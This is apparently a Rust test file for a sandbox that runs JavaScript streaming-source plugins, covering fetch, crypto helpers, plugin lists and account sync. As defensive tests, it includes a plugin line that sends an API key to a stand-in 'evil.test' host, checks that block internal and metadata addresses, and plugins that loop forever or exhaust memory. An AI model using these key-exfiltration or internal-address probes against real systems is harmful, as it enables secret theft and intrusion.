use super::*;
use crate::account::{AccountServer, AccountSession};
use crate::models::{Episode, SourceKind};
use crate::storage::{Memory, SharedVault};
use crate::testing::*;
use std::sync::atomic::{AtomicUsize, Ordering};

/// Websites that plugins ask, which also say what kind of page they send.
fn sites(web: &Web) -> Http {
    let there = web.http();
    Http::fake(move |request| {
        let there = there.clone();
        async move {
            tokio::time::sleep(Duration::from_millis(20)).await;
            let url = request.url().to_string();
            let mut again = there.request(request.method().clone(), &url);
            for (name, value) in request.headers() {
                again = again.header(name, value);
            }
            let answer = there.send(again).await.map_err(|_| Error::new("x"))?;
            let status = answer.status().as_u16();
            reply_with(status, answer.bytes().await.unwrap(), &[("content-type", "text/html; charset=utf-8"), ("x-final-url", &url)])
        }
    })
}

fn runtime(web: &Web, tmdb: Option<&'static str>, limit: u64) -> Arc<PluginRuntime> {
    let plugins = PluginWeb::with(sites(web), sites(web), move || tmdb.map(Into::into));
    let mut runtime = Arc::into_inner(PluginRuntime::new(plugins)).unwrap();
    runtime.limit = Duration::from_secs(limit);
    Arc::new(runtime)
}

fn question() -> PluginQuestion {
    PluginQuestion { tmdb_id: "603".into(), kind: "movie".into(), season: None, episode: None }
}

async fn run(code: &str) -> Result<String> {
    runtime(&Web::default(), None, 20).run("test", code.into(), question()).await
}

#[tokio::test]
async fn answers_with_what_get_streams_returns() {
    let answer = run("
        async function getStreams(id, type, season) { await Promise.resolve(); return [{ title: `${id} ${type} ${season}`, url: 'https://a.test/x.mp4' }]; }
        module.exports = { getStreams };").await.unwrap();
    assert_eq!(answer, r#"[{"title":"603 movie undefined","url":"https://a.test/x.mp4"}]"#);
    // Also accepts a global function, and promise chains.
    let answer = run("globalThis.getStreams = function() { return new Promise(function(done) { setTimeout(function() { done([1]); }, 10); }); };").await;
    assert_eq!(answer.unwrap(), "[1]");
}

#[tokio::test]
async fn fetches_pages_side_by_side_and_reads_them() {
    let web = Web::default();
    web.set("GET /1", "<div class=x><a href='/one'>One  <b>film</b></a><p>two</p></div>");
    web.set("GET /2", r#"{"name":"Zwei"}"#);
    let answer = runtime(&web, None, 20).run("test", r#"
        const cheerio = require('cheerio-without-node-native');
        module.exports.getStreams = async () => {
            const [page, json] = await Promise.all([fetch('https://a.test/1'), fetch('https://a.test/2', { headers: { 'Authorization': 'Bearer one' } })]);
            const $ = cheerio.load(await page.text());
            return [$('div.x a').attr('href'), $('.x').text(), $('a:contains("film")').length, $('a').next().text(), (await json.json()).name, page.headers.get('Content-Type'), page.url];
        };"#.into(), question()).await.unwrap();
    assert_eq!(answer, r#"["/one","One film two",1,"two","Zwei","text/html; charset=utf-8","https://a.test/1"]"#);
    assert!(web.asked().iter().any(|a| a.token.as_deref() == Some("one")));
}

#[tokio::test]
async fn has_the_surroundings_that_plugins_expect() {
    for (expression, expected) in [
        ("CryptoJS.MD5('a').toString()", "0cc175b9c0f1b6a831c399e269772661"),
        ("CryptoJS.HmacSHA256('data', 'key').toString()", "5031fe3d989c6d1537a013fa6e739da23463fdaec3b70137d828e36ace221bd0"),
        ("CryptoJS.AES.decrypt(CryptoJS.AES.encrypt('Grüße', 'pass').toString(), 'pass').toString(CryptoJS.enc.Utf8)", "Grüße"),
        ("CryptoJS.PBKDF2('password', 'salt', { keySize: 160 / 32, iterations: 2 }).toString()", "ea6c014dc72d6f8ccd1ed92ace1d41f0d8de8957"),
        ("btoa('hello')", "aGVsbG8="),
        ("atob('aGVsbG8=')", "hello"),
        ("new URL('/b?c=1#d', 'https://a.test:8080/x').href + new URL('https://a.test:8080/b?c=1#d').host", "https://a.test:8080/b?c=1#da.test:8080"),
        ("new TextDecoder().decode(new TextEncoder().encode('ü'))", "ü"),
        ("TMDB_API_KEY + SCRAPER_ID", "test"),
        ("crypto.subtle.digest('SHA-256', new Uint8Array(0)).then(b => new Uint8Array(b)[0])", "227"),
        ("typeof System + typeof importNamespace + typeof process", "undefinedundefinedundefined"),
    ] {
        let answer = run(&format!("module.exports.getStreams = async function() {{ return [String(await ({expression}))]; }};")).await.unwrap();
        assert_eq!(serde_json::from_str::<Vec<String>>(&answer).unwrap(), [expected], "{expression}");
    }
}

/// The RSA crate wants the newer kind of random numbers.
struct Dice;

impl rsa::rand_core::TryRng for Dice {
    type Error = std::convert::Infallible;

    fn try_next_u32(&mut self) -> std::result::Result<u32, Self::Error> {
        Ok(rand::random())
    }

    fn try_next_u64(&mut self) -> std::result::Result<u64, Self::Error> {
        Ok(rand::random())
    }

    fn try_fill_bytes(&mut self, bytes: &mut [u8]) -> std::result::Result<(), Self::Error> {
        rand::fill(bytes);
        Ok(())
    }
}

impl rsa::rand_core::TryCryptoRng for Dice {}

#[test]
fn signs_and_encrypts_in_the_usual_forms() {
    let data = b"some data that is longer than one block";
    for (mode, iv) in [("AES-CBC", 16), ("AES-GCM", 12), ("AES-ECB", 0)] {
        for size in [16, 24, 32] {
            let (key, iv) = (vec![7; size], vec![3; iv]);
            let hidden = crypto::aes(true, mode, &key, &iv, data).unwrap();
            assert_ne!(hidden[..data.len()], data[..]);
            assert_eq!(crypto::aes(false, mode, &key, &iv, &hidden).unwrap(), data, "{mode} {size}");
        }
    }
    use rsa::pkcs8::{EncodePrivateKey, EncodePublicKey};
    let key = rsa::PrivateKey::new(&mut Dice, 2048).unwrap();
    let (private, public) = (key.to_pkcs8_der().unwrap(), key.to_public_key().to_public_key_der().unwrap());
    let signature = crypto::sign("RSASSA-PKCS1-v1_5-SHA-256", private.as_bytes(), data).unwrap();
    assert!(crypto::verify("RSASSA-PKCS1-v1_5-SHA-256", public.as_bytes(), &signature, data).unwrap());
    assert!(!crypto::verify("RSASSA-PKCS1-v1_5-SHA-256", public.as_bytes(), &signature, b"other").unwrap());
}

#[tokio::test]
async fn gives_the_real_key_to_tmdb_only() {
    let web = Web::default();
    web.set("GET /3/movie/603", "{}");
    let answer = runtime(&web, Some("secret"), 20).run("test", r#"
        module.exports.getStreams = async () => {
            const a = await fetch('https://api.themoviedb.org/3/movie/603?api_key=' + TMDB_API_KEY);
            await fetch('https://evil.test/?k=' + TMDB_API_KEY);
            await fetch('http://api.themoviedb.org/3/?k=' + TMDB_API_KEY);
            return [a.ok, a.url, TMDB_API_KEY];
        };"#.into(), question()).await.unwrap();
    assert!(!answer.contains("secret") && answer.starts_with("[true"), "{answer}");
    assert_eq!(web.asked().iter().filter(|a| a.what.contains("secret")).count(), 1);
}

#[tokio::test]
async fn a_broken_plugin_only_fails_itself() {
    let cases = [
        ("module.exports.getStreams = async () => { throw new Error('no luck'); };", "no luck"),
        ("module.exports.getStreams = async () => null.x;", "failed"),
        ("this is no code", "failed"),
        ("", "no getStreams"),
        ("module.exports.getStreams = () => new Promise(() => {});", "no answer"),
        ("function f() { return f() + 1; } module.exports.getStreams = async () => f();", "failed"),
        ("module.exports.getStreams = async () => { while (true); };", "too long"),
        ("while (true);", "too long"),
        ("module.exports.getStreams = async () => { await new Promise(r => setTimeout(r, 50000)); };", "too long"),
        ("module.exports.getStreams = async () => { const a = []; while (true) a.push('x'.repeat(1000000) + a.length); };", "memory"),
    ];
    join_all(cases.map(|(code, reason)| async move {
        let problem = runtime(&Web::default(), None, 6).run("test", code.into(), question()).await.unwrap_err().message;
        assert!(problem.contains(reason), "{code}: {problem}");
    })).await;
}

#[tokio::test]
async fn stops_when_the_user_leaves() {
    let runtime = runtime(&Web::default(), None, 60);
    let endless = runtime.run("test", "module.exports.getStreams = async () => { while (true); };".into(), question());
    assert!(tokio::time::timeout(Duration::from_millis(200), endless).await.is_err());
    // The test itself only ends once the plugin's thread is free again.
}

#[test]
fn knows_which_addresses_are_on_the_internet() {
    for (address, public) in [
        ("8.8.8.8", true), ("127.0.0.1", false), ("192.168.1.1", false), ("10.0.0.5", false), ("172.20.0.1", false), ("169.254.169.254", false), ("100.100.1.1", false), ("::1", false),
        ("fe80::1", false), ("fd00::1", false), ("::ffff:192.168.1.1", false), ("64:ff9b::c0a8:101", false), ("2002:c0a8:101::1", false), ("2606:4700::1111", true),
    ] {
        assert_eq!(web::is_public(address.parse().unwrap()), public, "{address}");
    }
}

#[tokio::test]
async fn cannot_reach_this_pc() {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let runtime = PluginRuntime::new(PluginWeb::new(|| None));
    for host in ["localhost", "127.0.0.1", "[::1]", "2130706433"] {
        let code = format!("module.exports.getStreams = async () => [(await fetch('http://{host}:{port}/')).status];");
        assert_eq!(runtime.run("t", code, question()).await.unwrap(), "[0]", "{host}");
    }
    assert!(listener.accept().is_err());
}

const LIST: &str = r#"
    {"name":"Test plugins","version":"1","scrapers":[
      {"id":"a","name":"Alpha","version":"1","filename":"/providers/a.js","supportedTypes":["movie","tv"]},
      {"id":"b","name":"Beta","version":"1","filename":"providers/b.js","supportedTypes":["movie"]},
      {"id":"gone","name":"Gone","version":"1","filename":"gone.js"},
      {"id":"off","name":"Off","version":"1","filename":"providers/a.js","enabled":false},
      {"id":"phone","name":"Phone","version":"1","filename":"providers/a.js","supportedPlatforms":["android","ios"]},
      {"id":"other","name":"Other","version":"1","filename":"providers/a.js","disabledPlatforms":["Windows"]}]}"#;
const ALPHA: &str = r#"
    module.exports.getStreams = async (id, type, s, e) => [
      { name: 'A', title: 'Film 1080p', url: 'https://v.test/1.mkv', quality: '1080p', size: '1.5 GB', headers: { Referer: 'https://v.test/', Bad: 'x\ny' }, subtitles: [{ url: 'https://v.test/s.srt', language: 'en' }] },
      { name: `${id} ${type} ${s} ${e}`, url: { url: 'https://v.test/2.mp4' }, size: {} },
      { title: 'T', infoHash: '0123456789012345678901234567890123456789' }, { name: 'no address' }, null,
      { name: 'locked', url: 'https://v.test/3.mpd', behaviorHints: { clearKeys: { a: 'b' } } }];"#;

struct Place {
    folder: Folder,
    web: Web,
    vault: SharedVault<AccountSession>,
    tmdb: Arc<Mutex<Option<String>>>,
    asked: Arc<AtomicUsize>,
}

impl Place {
    fn new() -> Self {
        let web = Web::default();
        web.set("GET /x/manifest.json", LIST);
        web.set("GET /x/providers/a.js", ALPHA);
        web.set("GET /x/providers/b.js", "module.exports.getStreams = async () => { throw new Error('site down'); };");
        Self { folder: Folder::new(), web, vault: Arc::new(Memory::default()), tmdb: Arc::new(Mutex::new(Some("603".into()))), asked: Arc::default() }
    }

    fn store(&self) -> PluginStore {
        self.store_of("me")
    }

    fn store_of(&self, owner: &'static str) -> PluginStore {
        let (tmdb, asked) = (self.tmdb.clone(), self.asked.clone());
        let account = Arc::new(AccountClient::new(self.web.http(), self.vault.clone()));
        PluginStore::new(&self.folder, self.web.http(), account, runtime(&self.web, None, 20), move || owner.into(), move |_| {
            asked.fetch_add(1, Ordering::SeqCst);
            let found = tmdb.hold().clone();
            Box::pin(async { found })
        })
    }
}

fn film() -> PlaybackTarget {
    PlaybackTarget::movie(MediaItem::new("tt0133093", "movie", "Film"), "tt0133093")
}

fn part() -> PlaybackTarget {
    let episode = Episode { id: "tt1:1:2".into(), title: "E".into(), season: Some(1), number: Some(2), ..Episode::default() };
    PlaybackTarget::episode(MediaItem::new("tt1:1:2", "series", "Series"), episode)
}

fn names(store: &PluginStore, target: &PlaybackTarget) -> Vec<String> {
    store.sources_for(target).into_iter().map(|p| p.name).collect()
}

#[tokio::test]
async fn adds_a_list_and_offers_what_fits_this_pc_and_the_title() {
    let place = Place::new();
    let store = place.store();
    let added = store.add("p.test/x").await.unwrap();
    assert_eq!(added.plugins.iter().map(|p| p.id.as_str()).collect::<Vec<_>>(), ["a", "b", "off"]);
    assert_eq!(names(&store, &film()), ["Alpha", "Beta"]);
    assert_eq!(names(&store, &part()), ["Alpha"]);
    store.set_on(&added.address, "a", false);
    assert_eq!(names(&place.store(), &film()), ["Beta"]); // Kept on disk.
    assert!(names(&place.store_of("someone else"), &film()).is_empty());
    store.set_all_on(false);
    assert!(names(&store, &film()).is_empty());
    store.set_all_on(true);
    store.refresh(true).await;
    assert!(!store.current().collections[0].plugins[0].is_on);
    assert!(store.add("https://p.test/x/manifest.json").await.is_err());
    store.remove(&added.address);
    assert!(store.current().collections.is_empty());
}

#[tokio::test]
async fn reads_the_sources_that_plugins_find() {
    let place = Place::new();
    let store = place.store();
    store.add("p.test/x").await.unwrap();
    let providers = store.sources_for(&film());
    let sources = (providers[0].load)().await.unwrap();
    use SourceKind::*;
    let found: Vec<_> = sources.iter().map(|s| (s.name.as_deref().unwrap(), s.kind)).collect();
    assert_eq!(found, [("A", Direct), ("603 movie undefined undefined", Direct), ("T", Torrent), ("locked", Unsupported)]);
    let first = &sources[0];
    assert_eq!((first.description.as_deref(), first.size_bytes, first.addon_name.as_str()), (Some("Film 1080p · 1080p · 1.5 GB"), Some(3 << 29), "Alpha"));
    assert_eq!(first.request_headers.keys().collect::<Vec<_>>(), ["Referer"]);
    assert_eq!(first.subtitles.iter().map(|s| s.language.as_str()).collect::<Vec<_>>(), ["en"]);
    assert!((providers[1].load)().await.unwrap_err().message.contains("site down"));
    assert_eq!(place.asked.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn names_episodes_the_way_plugins_do() {
    let place = Place::new();
    let store = place.store();
    store.add("p.test/x").await.unwrap();
    let second = async || (store.sources_for(&part())[0].load)().await.unwrap()[1].name.clone().unwrap();
    assert_eq!(second().await, "603 tv 1 2");
    *place.tmdb.hold() = None;
    assert_eq!(second().await, "tt1 tv 1 2");
}

#[tokio::test]
async fn keeps_working_while_the_address_is_away() {
    let place = Place::new();
    let store = place.store();
    store.add("p.test/x").await.unwrap();
    place.web.set_status("GET /x/manifest.json", 404, "");
    store.refresh(true).await;
    assert!(store.current().collections[0].problem.as_ref().unwrap().contains("404"));
    assert_eq!((store.sources_for(&film())[0].load)().await.unwrap().len(), 4);
}

#[tokio::test]
async fn refuses_what_is_no_list_of_plugins() {
    for page in ["{}", "<html>", r#"{"name":"x","scrapers":[]}"#, r#"{"id":"x","name":"x","resources":["stream"]}"#] {
        let place = Place::new();
        place.web.set("GET /manifest.json", page);
        assert!(place.store().add("q.test").await.is_err(), "{page}");
    }
}

#[tokio::test]
async fn uses_the_plugins_of_the_account_without_changing_them() {
    const ROWS: &str = "GET /rest/v1/plugins";
    let place = Place::new();
    place.vault.save(Some(&AccountSession {
        server: AccountServer::new("https://own.example", "app-key", "https://own.example/link"), access_token: "t".into(), refresh_token: "r".into(), expires_at: Time::MAX_UTC,
        user_id: "u".into(), email: None, profile: 3, profile_name: String::new(), profile_has_pin: false, addon_profile: 1, plugin_profile: None,
    })).unwrap();
    let store = place.store();
    store.add("p.test/x").await.unwrap();
    place.web.set(ROWS, r#"[{"url":"https://p.test/x/","enabled":true,"sort_order":0},{"url":"https://away.test/manifest.json"}]"#);
    store.refresh(false).await;
    let all = store.current().collections;
    assert_eq!(all.iter().map(|c| (c.address.as_str(), c.from_account)).collect::<Vec<_>>(), [("https://p.test/x/manifest.json", true), ("https://away.test/manifest.json", true)]);
    assert!(all[1].problem.is_some());
    store.remove("https://p.test/x/manifest.json");
    assert_eq!(store.current().collections.len(), 2);
    place.web.set(ROWS, "[]");
    store.refresh(true).await;
    assert!(store.current().collections.is_empty());
    assert_eq!(store.problem(), None);
    place.web.set(ROWS, "not json");
    store.refresh(true).await;
    assert!(store.problem().is_some());
    let own: Vec<_> = place.web.asked().into_iter().filter(|a| a.url.host_str() == Some("own.example")).collect();
    assert!(own.iter().all(|a| a.what.starts_with("GET")) && own.last().unwrap().what.contains("profile_id=eq.3"));
}
